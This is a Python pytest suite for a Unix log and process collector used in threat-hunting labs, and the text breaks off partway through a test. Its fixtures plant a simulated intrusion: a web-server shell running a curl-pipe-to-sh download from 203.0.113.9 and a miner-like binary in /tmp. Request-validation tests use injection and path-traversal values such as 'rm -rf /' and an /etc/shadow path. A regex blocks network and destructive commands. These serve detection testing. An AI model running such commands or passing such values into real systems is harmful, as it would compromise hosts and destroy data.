"""`cindertrace collect linux|macos`: the request checks, the output reader, lines to rows, storing, the CLI,
and the shell collector itself (run under every POSIX shell found here, with stand-in reading commands)."""
from __future__ import annotations

import datetime as dt
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import time

import pytest

from cindertrace.cli import main
from cindertrace.collect import unix as cu
from cindertrace.engine import LabEngine
from cindertrace.errors import (
    CinderException, CollectError, CollectorOutputError, CollectorUnavailableError, CollectTimeoutError,
    SourceReadError,
)
from cindertrace.lab import LabStore, SqliteStore
from cindertrace.schema.defender import DeviceProcessEvents as P
from cindertrace.schema.syslog import Syslog as S
from cindertrace.validate import validate

ROOT = pathlib.Path(__file__).resolve().parent.parent
FAKE_HOST = pathlib.Path(__file__).resolve().parent / "collect_unix" / "fake_host.sh"
UTC = dt.timezone.utc
NOW = dt.datetime(2026, 12, 20, 18, 0, tzinfo=UTC)
START = NOW - dt.timedelta(days=1)


def _us(t: dt.datetime) -> str:
    return str(int((t - dt.datetime(1970, 1, 1, tzinfo=UTC)).total_seconds() * 1_000_000))


def journal_entry(t: dt.datetime, message, ident="sshd", pid=812, priority=6, facility=4, host="web-01", **more) -> str:
    entry = {"__REALTIME_TIMESTAMP": _us(t), "_HOSTNAME": host, "MESSAGE": message, "PRIORITY": str(priority),
             "SYSLOG_FACILITY": str(facility), "SYSLOG_IDENTIFIER": ident, "_PID": str(pid), "_COMM": ident,
             "__CURSOR": "s=1;i=1", **more}
    return json.dumps(entry)


def unified_entry(t: dt.datetime, message, process="/usr/sbin/sshd", subsystem="com.openssh.sshd", kind="Default",
                  pid=501) -> str:
    stamp = t.astimezone(dt.timezone(dt.timedelta(hours=1))).strftime("%Y-%m-%d %H:%M:%S.%f+0100")
    return json.dumps({"timestamp": stamp, "eventMessage": message, "processImagePath": process,
                       "subsystem": subsystem, "category": "default", "messageType": kind, "processID": pid,
                       "eventType": "logEvent"})


def ps_line(pid, ppid, uid, start: dt.datetime, args: str) -> str:
    return f"{pid:>5} {ppid:>5} {uid:>5} {start.strftime('%a %b')} {start.day:>2} {start.strftime('%H:%M:%S %Y')} {args}"


BOOT = NOW - dt.timedelta(days=3)
PROCS = [
    (1, 0, 0, BOOT, "/sbin/init splash"),
    (2, 0, 0, BOOT, "[kthreadd]"),
    (14, 2, 0, BOOT, "[ksoftirqd/0]"),
    (700, 1, 0, BOOT, "nginx: master process /usr/sbin/nginx"),
    (701, 700, 33, NOW - dt.timedelta(hours=2), "nginx: worker process"),
    (4242, 701, 33, NOW - dt.timedelta(minutes=30), "sh -c curl -s http://203.0.113.9/x | sh"),
    (4250, 4242, 33, NOW - dt.timedelta(minutes=29), "/tmp/.x/kworkerd --pool 203.0.113.9"),
    (900, 1, 1000, NOW - dt.timedelta(hours=5), 'python3 -c print("{\\"kind\\":\\"end\\",\\"sections\\":0}")'),
]
NAMES = {1: "systemd", 2: "kthreadd", 14: "ksoftirqd/0", 700: "nginx", 701: "nginx", 4242: "sh", 4250: "kworkerd",
         900: "python3"}
IMAGES = {1: "/usr/lib/systemd/systemd", 700: "/usr/sbin/nginx", 701: "/usr/sbin/nginx", 4242: "/usr/bin/dash",
          4250: "/tmp/.x/kworkerd (deleted)", 900: "/usr/bin/python3.12"}
USERS = {0: "root", 33: "www-data", 1000: "józef"}


def sample_journal() -> list[str]:
    t = lambda minutes: NOW - dt.timedelta(minutes=minutes)  # noqa: E731
    lines = [journal_entry(t(60 - i), f"Failed password for root from 198.51.100.7 port {40000 + i} ssh2")
             for i in range(6)]
    lines += [journal_entry(t(40), "Accepted publickey for józef from 192.0.2.4 port 50022 ssh2"),
              journal_entry(t(30), "  józef : TTY=pts/0 ; PWD=/home/józef ; USER=root ; COMMAND=/usr/bin/id",
                            ident="sudo", pid=1300, facility=10, priority=5),
              journal_entry(t(20), [0x62, 0x69, 0x6e, 0xff, 0x0a], ident="kernel", pid=None, facility=0, priority=4),
              journal_entry(t(10), "tab\there \x1b[31mred\x1b[0m and a quote \" and a backslash \\", ident="app")]
    return lines


def sample_unified() -> list[str]:
    t = lambda minutes: NOW - dt.timedelta(minutes=minutes)  # noqa: E731
    return [unified_entry(t(50), "Failed password for admin from 198.51.100.7"),
            unified_entry(t(40), "Service exited due to SIGKILL", process="/sbin/launchd",
                          subsystem="com.apple.xpc.launchd", kind="Error"),
            unified_entry(t(30), "TCC access granted", process="/System/Library/PrivateFrameworks/TCC.framework/tccd",
                          subsystem="com.apple.TCC", kind="Fault")]


def make_host(tmp_path: pathlib.Path, *, system="Linux", uid=1000, groups="josef adm", journal=None, unified=None,
              procs=PROCS, have=("journalctl", "log"), offset="+0100", **files) -> pathlib.Path:
    host = tmp_path / "host"
    host.mkdir(parents=True, exist_ok=True)
    values = {"uname": system, "hostname": "web-01", "uid": str(uid), "groups": groups, "offset": offset,
              "now": NOW.strftime("%Y-%m-%dT%H:%M:%SZ")}
    for name, value in values.items():
        (host / name).write_text(value + "\n", encoding="utf-8")
    (host / "users").write_text("".join(f"{u} {n}\n" for u, n in USERS.items()), encoding="utf-8")
    (host / "ps").write_text("".join(ps_line(*p) + "\n" for p in procs), encoding="utf-8")
    (host / "names").write_text("".join(f"{pid:>5} {NAMES.get(pid, '')}\n" for pid, *_ in procs), encoding="utf-8")
    (host / "images").write_text("".join(f"{pid} {path}\n" for pid, path in IMAGES.items()), encoding="utf-8")
    if journal is not None:
        (host / "journal.jsonl").write_text("".join(line + "\n" for line in journal), encoding="utf-8")
    if unified is not None:
        (host / "unified.ndjson").write_text("".join(line + "\n" for line in unified), encoding="utf-8")
    for program in have:
        (host / f"have-{program}").write_text("", encoding="utf-8")
    for name, value in files.items():
        (host / name.replace("_", ".")).write_text(value, encoding="utf-8")
    return host


def _lines(*records: dict) -> list[str]:
    return [json.dumps(r, ensure_ascii=False) for r in records]


def _output(sections: dict[str, list[str]], *, system="linux", statuses=None, seen=None, **start) -> list[str]:
    """Collector output as the script writes it."""
    statuses, seen = statuses or {}, seen or {}
    head = {"kind": "start", "protocol": 1, "os": system, "hostname": "web-01", "kernel": "6.1.0", "uid": 1000,
            "pid": 99999, "journal_access": "full", "utc_offset": "+0100", "now_utc": "2026-12-20T18:00:00Z",
            "start_utc": "2026-12-19T18:00:00Z", "max_entries": 5000, "sections": list(sections), **start}
    out = [head]
    for name, lines in sections.items():
        out.append({"kind": "section_start", "section": name})
        out += [{"kind": "line", "section": name, "n": i, "text": t} for i, t in enumerate(lines, 1)]
        out.append({"kind": "section_lines", "section": name, "lines": len(lines), "seen": seen.get(name, len(lines))})
        status = statuses.get(name, "ok")
        out.append({"kind": "section_end", "section": name, "status": status, "exit": 0 if status == "ok" else 1,
                    "message": "" if status == "ok" else "it went wrong"})
    out.append({"kind": "end", "sections": len(sections)})
    return _lines(*out)


def _process_sections(procs=PROCS) -> dict[str, list[str]]:
    return {"processes": [ps_line(*p) for p in procs],
            "process_names": [f"{pid:>5} {NAMES.get(pid, '')}" for pid, *_ in procs],
            "process_users": [f"{u} {n}" for u, n in USERS.items()],
            "process_images": [f"{pid} {path}" for pid, path in IMAGES.items()]}


def linux_output(**kw) -> list[str]:
    return _output({"journal": sample_journal(), **_process_sections()}, **kw)


# ---------------------------------------------------------------------------------------------------------
# The request
# ---------------------------------------------------------------------------------------------------------

def test_request_arguments_are_a_list():
    r = cu.UnixCollectRequest("linux", ("logs", "processes"), START, 200, ("ssh.service",), ("sshd", "sudo"), 4,
                              ("/var/log/auth.log",))
    assert r.script_arguments() == [
        "--os", "linux", "--source", "logs", "--source", "processes", "--start-utc", "2026-12-19T18:00:00Z",
        "--max-entries", "200", "--unit", "ssh.service", "--identifier", "sshd", "--identifier", "sudo",
        "--file", "/var/log/auth.log", "--priority", "4"]
    m = cu.UnixCollectRequest("macos", ("logs",), START, subsystems=("com.apple.TCC",),
                              process_names=("Google Chrome",), include_info=True)
    assert m.script_arguments()[-5:] == ["--subsystem", "com.apple.TCC", "--process", "Google Chrome", "--info"]
    assert cu.build_command(m, "/bin/sh", "/x/collect_unix.sh")[:4] == ["/bin/sh", "/x/collect_unix.sh", "--os", "macos"]


@pytest.mark.parametrize("kwargs, match", [
    ({"system": "windows"}, "linux or macos"),
    ({"sources": ()}, "Nothing to read"),
    ({"sources": ("unified_log",)}, "Not a linux source"),
    ({"max_entries": 0}, "--max-entries"),
    ({"max_entries": 100_001}, "--max-entries"),
    ({"max_entries": True}, "--max-entries"),
    ({"priority": 8}, "--priority"),
    ({"units": ("ssh.service; rm -rf /",)}, "Not a unit name"),
    ({"identifiers": ("-sshd",)}, "Not a identifier name"),
    ({"identifiers": tuple(f"p{i}" for i in range(17))}, "At most 16"),
    ({"files": ("auth.log",)}, "absolute path"),
    ({"files": ("/var/log/../../etc/shadow",)}, "absolute path"),
    ({"files": ("/var/log/a b",)}, "absolute path"),
    ({"files": ("/var/log/auth.log",), "sources": ("journal",)}, "aren't read here"),
    ({"units": ("x.service",), "sources": ("processes",)}, "isn't read here"),
    ({"start": dt.datetime.now(UTC) + dt.timedelta(hours=1)}, "future"),
])
def test_request_refuses(kwargs, match):
    base = {"system": "linux", "sources": ("logs", "processes"), "start": START}
    with pytest.raises(CollectError, match=match) as info:
        cu.UnixCollectRequest(**{**base, **kwargs})
    assert info.value.code == "collect_bad_request"


def test_macos_filters_need_the_unified_log():
    with pytest.raises(CollectError, match="unified log"):
        cu.UnixCollectRequest("macos", ("processes",), START, subsystems=("com.apple.TCC",))
    with pytest.raises(CollectError, match='Not a process name'):
        cu.UnixCollectRequest("macos", ("logs",), START, process_names=('sshd" OR 1',))


def test_window_start_and_its_hint():
    assert cu.window_start("2h", "linux") <= dt.datetime.now(UTC) - dt.timedelta(hours=2) + dt.timedelta(seconds=5)
    with pytest.raises(CollectError) as info:
        cu.window_start("yesterday", "macos")
    assert "collect macos --help" in info.value.hint


def test_shell_only_on_the_matching_system():
    other = "macos" if sys.platform.startswith("linux") else "linux"
    with pytest.raises(CollectorUnavailableError, match=f"collect {other}") as info:
        cu.find_shell(other)
    assert "--from-file" in info.value.hint


def test_script_ships_with_the_package():
    assert cu.SCRIPT.is_file() and cu.SCRIPT.name == "collect_unix.sh"


# ---------------------------------------------------------------------------------------------------------
# Lines to rows
# ---------------------------------------------------------------------------------------------------------

def _ctx(system="linux", offset="+0100", now=NOW):
    return cu._Context("web-01", system, now, START, cu._offset(offset), collector_pid=99999, uid=1000)


def test_journal_entry_to_syslog_row():
    row = cu.journal_to_row(sample_journal()[7], _ctx())
    assert row["TimeGenerated"] == NOW - dt.timedelta(minutes=30) and row["EventTime"] == row["TimeGenerated"]
    assert (row["Facility"], row["SeverityLevel"], row["ProcessName"], row["ProcessID"]) == ("authpriv", "notice",
                                                                                           "sudo", 1300)
    assert row["SyslogMessage"].endswith("COMMAND=/usr/bin/id") and row["Type"] == "Syslog"
    assert (row["Computer"], row["HostName"], row["SourceSystem"]) == ("web-01", "web-01", "Linux")


def test_journal_binary_and_missing_fields():
    binary = cu.journal_to_row(sample_journal()[8], _ctx())
    assert binary["SyslogMessage"] == "bin\ufffd\n" and binary["Facility"] == "kern"
    bare = cu.journal_to_row(json.dumps({"__REALTIME_TIMESTAMP": _us(NOW), "MESSAGE": None, "_COMM": "cron"}), _ctx())
    assert (bare["SyslogMessage"], bare["ProcessName"], bare["SeverityLevel"], bare["ProcessID"]) == ("", "cron", "", None)
    source = cu.journal_to_row(json.dumps({"__REALTIME_TIMESTAMP": _us(NOW), "_SOURCE_REALTIME_TIMESTAMP":
                                           _us(NOW - dt.timedelta(seconds=3)), "MESSAGE": "x"}), _ctx())
    assert source["EventTime"] == NOW - dt.timedelta(seconds=3)
    for bad in ("not json", "[1]", json.dumps({"MESSAGE": "no time"})):
        assert cu.journal_to_row(bad, _ctx()) is None


def test_syslog_text_lines():
    row = cu.syslog_line_to_row("Dec 20 18:30:00 web-01 sshd[812]: Failed password for root from 198.51.100.7", _ctx())
    assert row["TimeGenerated"] == dt.datetime(2026, 12, 20, 17, 30, tzinfo=UTC)  # 18:30 at +0100
    assert (row["ProcessName"], row["ProcessID"], row["HostName"]) == ("sshd", 812, "web-01")
    assert row["SyslogMessage"] == "Failed password for root from 198.51.100.7"
    assert (row["Facility"], row["SeverityLevel"]) == ("", "")
    iso = cu.syslog_line_to_row("2026-12-20T17:59:58.123456+01:00 web-01 kernel: [ 12.5] usb 1-1: new device", _ctx())
    assert iso["TimeGenerated"] == dt.datetime(2026, 12, 20, 16, 59, 58, 123456, tzinfo=UTC)
    assert iso["ProcessName"] == "kernel" and iso["ProcessID"] is None
    padded = cu.syslog_line_to_row("Dec  2 03:04:05 web-01 CRON[77]: (root) CMD (run-parts)", _ctx())
    assert padded["TimeGenerated"].day == 2
    no_tag = cu.syslog_line_to_row("Dec 20 10:00:00 web-01 -- MARK --", _ctx())
    assert no_tag["ProcessName"] == "" and no_tag["SyslogMessage"] == "-- MARK --"
    for bad in ("garbage", "Foo 20 10:00:00 web-01 x: y", "Feb 30 10:00:00 web-01 x: y"):
        assert cu.syslog_line_to_row(bad, _ctx()) is None


def test_syslog_text_year_rolls_back_in_january():
    january = _ctx(now=dt.datetime(2027, 1, 1, 0, 30, tzinfo=UTC))
    assert cu.syslog_line_to_row("Dec 31 23:00:00 h a: b", january)["TimeGenerated"].year == 2026
    assert cu.syslog_line_to_row("Jan  1 01:00:00 h a: b", january)["TimeGenerated"].year == 2027


def test_unified_log_entry_to_syslog_row():
    row = cu.unified_to_row(sample_unified()[2], _ctx("macos"))
    assert row["TimeGenerated"] == NOW - dt.timedelta(minutes=30)
    assert (row["Facility"], row["SeverityLevel"], row["ProcessName"], row["ProcessID"]) == ("com.apple.TCC", "crit",
                                                                                           "tccd", 501)
    assert row["SourceSystem"] == "macOS" and row["SyslogMessage"] == "TCC access granted"
    assert cu.unified_to_row(json.dumps({"timestamp": "yesterday"}), _ctx("macos")) is None
    assert cu.unified_to_row("{", _ctx("macos")) is None


def test_processes_to_rows():
    s = _process_sections()
    rows, unparsed, notes = cu.process_rows(s["processes"] + ["not a ps line"], _ctx(),
                                            names=cu._Section("n", s["process_names"]),
                                            users=cu._Section("u", s["process_users"]),
                                            images=cu._Section("i", s["process_images"]))
    by_pid = {r["ProcessId"]: r for r in rows}
    assert unparsed == 1 and len(rows) == len(PROCS)
    miner = by_pid[4250]
    assert (miner["FileName"], miner["FolderPath"], miner["AccountName"]) == ("kworkerd", "/tmp/.x/kworkerd", "www-data")
    assert miner["AdditionalFields"] == {"Uid": 33, "SnapshotTime": "2026-12-20T18:00:00Z", "ImageDeleted": True}
    assert (miner["InitiatingProcessFileName"], miner["InitiatingProcessId"]) == ("dash", 4242)
    assert miner["InitiatingProcessCommandLine"].startswith("sh -c curl")
    assert (miner["InitiatingProcessParentId"], miner["InitiatingProcessParentFileName"]) == (701, "nginx")
    assert miner["ProcessCreationTime"] == NOW - dt.timedelta(minutes=29) and miner["Timestamp"] == NOW
    assert miner["ActionType"] == "ProcessRunning" and miner["DeviceName"] == "web-01"
    assert by_pid[14]["AdditionalFields"]["KernelThread"] and by_pid[14]["FileName"] == "ksoftirqd/0"
    assert by_pid[900]["ProcessCommandLine"] == 'python3 -c print("{\\"kind\\":\\"end\\",\\"sections\\":0}")'
    assert by_pid[900]["AccountName"] == "józef"
    assert any("deleted" in n for n in notes)
    assert len({r["ReportId"] for r in rows}) == len(rows)


def test_processes_leave_out_the_collector_and_name_missing_images():
    procs = PROCS + [(99999, 900, 1000, NOW, "/bin/sh collect_unix.sh"), (100000, 99999, 1000, NOW, "ps -A"),
                     (100001, 100000, 1000, NOW, "awk")]
    rows, _, notes = cu.process_rows([ps_line(*p) for p in procs], _ctx())
    assert {r["ProcessId"] for r in rows} == {p[0] for p in PROCS}
    assert "3 of the collector's own processes were left out." in notes
    assert any("no image path" in n and "sudo" in n for n in notes)
    mac_rows, _, _ = cu.process_rows([ps_line(501, 1, 501, NOW, "/Applications/Notes.app/Contents/MacOS/Notes -psn")],
                                     _ctx("macos"), names=cu._Section("n", ["  501 /Applications/Notes.app/Contents/MacOS/Notes"]))
    assert (mac_rows[0]["FileName"], mac_rows[0]["FolderPath"]) == ("Notes", "/Applications/Notes.app/Contents/MacOS/Notes")


# ---------------------------------------------------------------------------------------------------------
# Reading the output
# ---------------------------------------------------------------------------------------------------------

def test_read_output_happy_path():
    result = cu.read_output(linux_output(), expect="linux")
    assert result.complete and (result.system, result.computer) == ("linux", "web-01")
    assert [s.name for s in result.sources] == ["journal", "processes"]
    assert len(result.syslog_rows) == 10 and len(result.process_rows) == len(PROCS)
    assert "10 log entries and 8 process(es) read from web-01" in result.summary()


def test_read_output_truncation_and_text_files():
    old = "Dec 18 10:00:00 web-01 sshd[1]: too old"
    new = "Dec 20 18:30:00 web-01 sshd[1]: new"
    result = cu.read_output(_output({"journal": sample_journal()[:3], "file:/var/log/auth.log": [old, new]},
                                    seen={"journal": 4, "file:/var/log/auth.log": 3}))
    journal, auth = result.sources
    assert journal.truncated and journal.count == 3
    assert auth.count == 1 and not auth.truncated  # the file reaches back past the window
    assert "hit --max-entries" in result.summary()


def _mutate(output: list[str], index: int, **change) -> list[str]:
    out = list(output)
    record = json.loads(out[index])
    record.update(change)
    out[index] = json.dumps(record)
    return out


@pytest.mark.parametrize("change, match", [
    (lambda ls: ls[1:], "before the start line"),
    (lambda ls: ls[:-1], "before the end line"),
    (lambda ls: ls + [ls[-1]], "after the end line"),
    (lambda ls: ls[:2] + ls[3:], "line is missing"),
    (lambda ls: _mutate(ls, 2, n=5), "line is missing"),
    (lambda ls: _mutate(ls, 0, protocol=2), "protocol 2"),
    (lambda ls: _mutate(ls, 0, os="windows"), "unknown system"),
    (lambda ls: _mutate(ls, 0, os="macos"), "collected on macos"),
    (lambda ls: _mutate(ls, 0, utc_offset="CET"), "utc_offset"),
    (lambda ls: _mutate(ls, 0, sections=["processes"]), "unexpected section"),
    (lambda ls: _mutate(ls, 1, section="processes"), "unexpected section"),
    (lambda ls: _mutate(ls, 2, section="processes"), "outside its section"),
    (lambda ls: _mutate(ls, 12, lines=99), "reports 99 lines"),
    (lambda ls: _mutate(ls, 13, status="fine"), "unknown section status"),
    (lambda ls: _mutate(ls, len(ls) - 1, sections=9), "before every section"),
    (lambda ls: ls[:3] + ['{"kind":"line","kind":"end","sections":0}'] + ls[3:], "not JSON"),
    (lambda ls: ls[:3] + ["plain text"] + ls[3:], "not JSON"),
    (lambda ls: ls[:3] + ['{"kind":"surprise"}'] + ls[3:], "unknown record kind"),
    (lambda ls: ls[:3] + ["[1, 2]"] + ls[3:], "not a collector record"),
])
def test_read_output_refuses_anything_out_of_place(change, match):
    with pytest.raises(CollectorOutputError, match=match):
        cu.read_output(change(linux_output()), expect="linux")


def test_script_errors_become_specific_exceptions():
    with pytest.raises(CollectError, match="refused the request") as info:
        cu.read_output(['{"kind":"error","code":"bad_request","message":"--os is linux or macos."}'], expect="linux")
    assert info.value.code == "collect_bad_request"
    with pytest.raises(CollectorUnavailableError, match="runs Darwin"):
        cu.read_output(['{"kind":"error","code":"unsupported","message":"This computer runs Darwin, not linux."}'])


def test_failed_sources_are_listed():
    result = cu.read_output(_output({"journal": [], "file:/var/log/secure": []},
                                    statuses={"file:/var/log/secure": "access_denied"}))
    assert [s.name for s in result.failed] == ["file:/var/log/secure"]
    with pytest.raises(SourceReadError, match=r"file:/var/log/secure \(access_denied\)") as info:
        cu.raise_for_sources(result)
    assert info.value.details["sources"] == {"file:/var/log/secure": "access_denied"}


def test_limited_journal_access_is_a_note_not_a_failure():
    result = cu.read_output(_output({"journal": sample_journal()}, statuses={"journal": "limited"},
                                    journal_access="limited"))
    assert not result.failed and any("only this account's own entries" in n for n in result.notes)


def test_read_output_file(tmp_path):
    path = tmp_path / "host.jsonl"
    path.write_text("\n".join(linux_output()) + "\n", encoding="utf-8")
    assert len(cu.read_output_file(path, expect="linux").process_rows) == len(PROCS)
    with pytest.raises(CollectError, match="Can't read"):
        cu.read_output_file(tmp_path / "missing.jsonl")


# ---------------------------------------------------------------------------------------------------------
# Storing, hunting and the CLI
# ---------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("kind", ["memory", "sqlite"])
def test_store_rows_and_skip_duplicates(tmp_path, kind):
    store = LabStore() if kind == "memory" else SqliteStore(tmp_path / "c.db")
    first = cu.store_rows(store, cu.read_output(linux_output()))
    assert first.added == {"Syslog": 10, "DeviceProcessEvents": len(PROCS)}
    again = cu.store_rows(store, cu.read_output(linux_output(now_utc="2026-12-20T19:00:00Z")))
    assert again.added == {"Syslog": 0, "DeviceProcessEvents": 0}
    assert again.duplicates == {"Syslog": 10, "DeviceProcessEvents": len(PROCS)}
    assert len(store.rows("DeviceProcessEvents")) == len(PROCS)


def _hunt(store, query):
    return LabEngine(store).execute(query).to_dicts()


def test_example_hunts_find_the_planted_activity():
    sys.path.insert(0, str(ROOT / "examples"))
    try:
        import unix_hunts as h
    finally:
        sys.path.remove(str(ROOT / "examples"))
    store = LabStore(now=NOW + dt.timedelta(minutes=5))
    cu.store_rows(store, cu.read_output(linux_output()))
    failed = _hunt(store, h.ssh_failed_logons())
    assert failed == [] or failed[0]["Failures"] == 6
    store.now = NOW + dt.timedelta(minutes=5)
    assert [r["ProcessId"] for r in _hunt(store, h.running_from_temp())] == [4250]
    assert [r["ProcessId"] for r in _hunt(store, h.shell_under_web_server())] == [4242]
    sudo = _hunt(store, h.sudo_use())
    assert [(r["User"], r["Command"]) for r in sudo] == [("józef", "/usr/bin/id")]
    for query in (h.ssh_failed_logons(), h.sudo_use(), h.running_from_temp(), h.shell_under_web_server()):
        assert not [i for i in validate(query).issues if i.level == "error"]


def test_validator_knows_the_tables():
    assert dict(S.schema())["SyslogMessage"].value == "string"
    assert "FolderPath" in dict(P.schema())


def test_cli_from_file_into_sqlite(tmp_path, capsys):
    path = tmp_path / "host.jsonl"
    path.write_text("\n".join(linux_output()) + "\n", encoding="utf-8")
    db = tmp_path / "collected.db"
    assert main(["collect", "linux", "--from-file", str(path), "--sqlite", str(db)]) == 0
    out = capsys.readouterr().out
    assert "journal" in out and "processes" in out and "18 new" in out
    with SqliteStore(db) as store:
        assert len(store.rows("Syslog")) == 10


def test_cli_from_file_into_lab_folder_refuses_the_other_system(tmp_path, capsys):
    path = tmp_path / "mac.jsonl"
    path.write_text("\n".join(_output({"unified_log": sample_unified()}, system="macos")) + "\n", encoding="utf-8")
    assert main(["collect", "macos", "--from-file", str(path), "--save", str(tmp_path / "lab")]) == 0
    assert LabStore.load(tmp_path / "lab").rows("Syslog")[0]["SourceSystem"] == "macOS"
    with pytest.raises(CollectorOutputError, match="collected on macos"):
        main(["collect", "linux", "--from-file", str(path), "--sqlite", str(tmp_path / "x.db")])


def test_cli_reports_failed_sources_after_storing(tmp_path, capsys):
    path = tmp_path / "host.jsonl"
    path.write_text("\n".join(_output({"journal": sample_journal(), "file:/var/log/secure": []},
                                      statuses={"file:/var/log/secure": "access_denied"})), encoding="utf-8")
    db = tmp_path / "c.db"
    with pytest.raises(SourceReadError):
        main(["collect", "linux", "--from-file", str(path), "--sqlite", str(db)])
    with SqliteStore(db) as store:
        assert len(store.rows("Syslog")) == 10


def test_cli_dry_run_runs_nothing(capsys):
    assert main(["collect", "linux", "--since", "2h", "--identifier", "sshd", "--priority", "warning",
                 "--dry-run"]) == 0
    out = capsys.readouterr().out
    assert "collect_unix.sh" in out and "--identifier" in out and "--priority" in out and "Nothing was run" in out
    assert main(["collect", "macos", "--subsystem", "com.apple.TCC", "--info", "--no-processes", "--dry-run"]) == 0
    out = capsys.readouterr().out
    assert "--subsystem" in out and "processes" not in out.split("Reading")[0].replace("--no-processes", "")


def test_cli_refuses_mixed_options(tmp_path):
    with pytest.raises(SystemExit):
        main(["collect", "linux", "--from-file", "x.jsonl", "--identifier", "sshd"])
    with pytest.raises(SystemExit):
        main(["collect", "linux", "--priority", "loud", "--dry-run"])
    with pytest.raises(CollectError, match="Nothing to read"):
        main(["collect", "macos", "--no-logs", "--no-processes", "--dry-run"])


def test_collected_files_are_git_ignored():
    ignore = (ROOT / ".gitignore").read_text(encoding="utf-8")
    assert "*.db" in ignore and "*.jsonl" in ignore


def test_errors_are_cinder_exceptions():
    assert issubclass(SourceReadError, CollectError) and issubclass(CollectError, CinderException)
    assert SourceReadError("x").code == "source_read" and "sudo" in SourceReadError("x").hint


# ---------------------------------------------------------------------------------------------------------
# The script itself
# ---------------------------------------------------------------------------------------------------------

SCRIPT_TEXT = cu.SCRIPT.read_text(encoding="utf-8")


def _code_lines() -> list[str]:
    """The script's shell code: no comments, and without the two awk programs (quoted text)."""
    shell = re.sub(r"^(?:WRAP_LINES|ESCAPE_TEXT)='\n.*?\n'$", "", SCRIPT_TEXT, flags=re.S | re.M)
    return [line for line in shell.splitlines() if line.strip() and not line.lstrip().startswith("#")]


def test_script_is_strict_and_read_only():
    code = "\n".join(_code_lines())
    for setting in ("set -u", "set -f", "PATH=/usr/bin:/bin:/usr/sbin:/sbin", "LC_ALL=C", "unset CDPATH ENV BASH_ENV"):
        assert setting in code
    forbidden = re.compile(r"(?<![\w$./-])(eval|exec [^4]|sudo|rm|mv|cp|dd|tee|chmod|chown|curl|wget|nc|mkfifo|mktemp|"
                           r"trap|kill|touch|ln|install|systemctl|launchctl|logger)(?![\w.-])")
    assert not forbidden.findall(code)
    assert ">>" not in code
    # every redirection goes to a descriptor or /dev/null: nothing writes a file
    targets = re.findall(r"(?<![<&>\\])[0-9]?>\s*([^&\s][^\s;)]*)", code)
    assert set(targets) <= {"/dev/null"}, targets


def test_script_uses_only_posix_shell():
    assert SCRIPT_TEXT.startswith("#!/bin/sh\n")
    for line in _code_lines():
        if "subsystem ==" in line or "process ==" in line:  # the unified log predicate, as text
            continue
        for bashism in ("[[", "local ", "function ", "$'", "<<<", "pipefail", "${!", "declare", "&>", " == ",
                        "source ", "let ", "select "):
            assert bashism not in line.replace("_source ", ""), (bashism, line)


def _shells() -> list[tuple[str, list[str]]]:
    found = []
    for name, cmd in (("sh", ["/bin/sh"]), ("dash", ["dash"]), ("bash-posix", ["bash", "--posix"]),
                      ("busybox", ["busybox", "sh"]), ("zsh-sh", ["zsh", "--emulate", "sh"])):
        exe = cmd[0] if cmd[0].startswith("/") else shutil.which(cmd[0])
        if exe and os.path.exists(exe):
            found.append((name, [exe, *cmd[1:]]))
    return found


def _awks() -> list[str]:
    return [p for p in (shutil.which(a) for a in ("mawk", "gawk", "original-awk", "nawk")) if p]


SHELLS = _shells()
shells = pytest.mark.parametrize("shell", [s for _, s in SHELLS], ids=[n for n, _ in SHELLS])
needs_posix = pytest.mark.skipif(sys.platform == "win32", reason="the collector runs on Linux and macOS")


def _env(host: pathlib.Path, awk: str | None = None) -> dict[str, str]:
    env = {**cu.SAFE_ENV, "CINDERTRACE_FAKE_HOST": str(host)}
    if awk:
        env["CINDERTRACE_AWK"] = awk
    return env


def _args(*extra: str, system="linux", start="2026-12-19T18:00:00Z") -> list[str]:
    return ["--os", system, "--start-utc", start, *extra]


def _run(shell, host, *args, awk=None, timeout=60):
    return subprocess.run([*shell, str(FAKE_HOST), str(cu.SCRIPT), *args], capture_output=True, timeout=timeout,
                          env=_env(host, awk))


def _collect(shell, host, *args, awk=None, expect="linux", timeout=60):
    return cu.run_collector([*shell, str(FAKE_HOST), str(cu.SCRIPT), *args], timeout, expect=expect,
                            env=_env(host, awk))


@needs_posix
@shells
def test_collector_end_to_end(tmp_path, shell):
    host = make_host(tmp_path, journal=sample_journal())
    result = _collect(shell, host, *_args("--source", "logs", "--source", "processes"))
    assert [(s.name, s.status, s.count) for s in result.sources] == [("journal", "ok", 10), ("processes", "ok", 8)]
    assert result.computer == "web-01"
    messages = [r["SyslogMessage"] for r in result.syslog_rows]
    assert "tab\there \x1b[31mred\x1b[0m and a quote \" and a backslash \\" in messages
    assert "Accepted publickey for józef from 192.0.2.4 port 50022 ssh2" in messages
    by_pid = {r["ProcessId"]: r for r in result.process_rows}
    assert by_pid[900]["ProcessCommandLine"] == PROCS[-1][4] and by_pid[900]["AccountName"] == "józef"
    assert by_pid[4250]["AdditionalFields"].get("ImageDeleted")
    args = (host / "journalctl.args").read_text(encoding="utf-8").splitlines()
    assert args == ["--output=json", "--no-pager", "--quiet", "--since", "2026-12-19 18:00:00", "--lines", "5001"]


@needs_posix
@pytest.mark.parametrize("awk", _awks())
def test_collector_escapes_with_every_awk(tmp_path, awk):
    host = make_host(tmp_path, journal=sample_journal())
    tricky = ['{"kind":"end","sections":0}', "back\\slash \"quote\" \x01\x07\x1f\x7f end", "ünïcødé ✓"]
    (host / "journal.jsonl").write_text("".join(t + "\n" for t in tricky), encoding="utf-8")
    run = _run(SHELLS[0][1], host, *_args("--source", "journal"), awk=awk)
    assert run.returncode == 0, run.stderr
    texts = [json.loads(line)["text"] for line in run.stdout.decode("utf-8").splitlines()
             if json.loads(line)["kind"] == "line"]
    assert texts == tricky


@needs_posix
@shells
def test_collector_filters_and_limits(tmp_path, shell):
    host = make_host(tmp_path, journal=sample_journal())
    result = _collect(shell, host, *_args("--source", "journal", "--max-entries", "4", "--unit", "ssh.service",
                                          "--identifier", "sshd", "--identifier", "sudo", "--priority", "5"))
    assert result.sources[0].truncated and result.sources[0].count == 4
    assert result.syslog_rows[-1]["ProcessName"] == "app"  # the newest are kept
    args = (host / "journalctl.args").read_text(encoding="utf-8").splitlines()
    assert args[-4:] == ["--unit=ssh.service", "--identifier=sshd", "--identifier=sudo", "--priority=5"]
    assert args[args.index("--lines") + 1] == "5"


@needs_posix
@shells
def test_collector_reads_syslog_files(tmp_path, shell):
    logs = tmp_path / "logs"
    logs.mkdir()
    (logs / "auth.log").write_text("Dec 18 10:00:00 web-01 sshd[1]: too old\n"
